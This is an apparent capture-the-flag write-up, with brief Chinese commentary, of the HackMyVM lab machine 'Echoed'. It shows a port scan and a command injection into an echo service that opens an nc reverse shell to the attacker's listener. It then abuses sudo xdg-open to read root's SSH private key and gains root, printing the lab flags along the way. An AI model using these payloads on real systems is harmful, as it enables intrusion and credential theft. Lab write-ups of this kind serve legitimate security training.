---
date: 2025-02-12T12:53:04+08:00
title : 'HackMyVM-Echoed'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.41 -p 22,80,4444 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 de:3a:50:8e:5d:21:09:7e:40:3f:b2:07:bb:41:08:7e (RSA)
|   256 5c:57:56:da:e5:1c:3e:bc:9a:a2:8d:6d:21:4e:bc:f9 (ECDSA)
|_  256 f8:aa:dc:d3:27:52:e3:99:32:98:45:5b:52:f0:bc:e1 (ED25519)
80/tcp   open  http    nginx 1.14.2
|_http-server-header: nginx/1.14.2
|_http-title: Site doesn't have a title (text/html).
4444/tcp open  krb524?
| fingerprint-strings:
|   GetRequest:
|     Command:Found illegal char.Command:
|   NULL:
|_    Command:
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port4444-TCP:V=7.95%I=7%D=2/11%Time=67AC2856%P=x86_64-pc-linux-gnu%r(NU
SF:LL,8,"Command:")%r(GetRequest,23,"Command:Found\x20illegal\x20char\.Com
SF:mand:");
MAC Address: 08:00:27:E0:F6:61 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

关机重启

```text
$ nc 192.168.1.41 4444
Command:

Command:q
Found illegal char.Command:w
Executing:echo "w"
w
Command:e
Executing:echo "e"
e
Command:r
Found illegal char.
```

用下面的命令复制下来执行结果可以看看什么可以用

```text
$ cat tmp| awk 'length($0)==1'| paste -sd ' '

Command:";w"
Executing:echo "";w""

 00:04:04 up 7 min,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
```

命令注入

```text
Command:";nc -e /bin/sh 3232235808 4444"
$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.41] 53414
id
uid=1000(charlie) gid=1000(charlie) groups=1000(charlie),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev)

charlie@echoed:~$ cat user.txt
HMVechocharlie

charlie@echoed:~$ sudo -l
Matching Defaults entries for charlie on echoed:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User charlie may run the following commands on echoed:
    (ALL : ALL) NOPASSWD: /usr/bin/xdg-open

charlie@echoed:~$ sudo xdg-open /root/.ssh/id_rsa
```

拿到私钥

```text
$ ssh -i id2_rsa root@192.168.1.41
root@echoed:~# id
uid=0(root) gid=0(root) groups=0(root)

root@echoed:~# cat root.txt
HMVcharlied
```
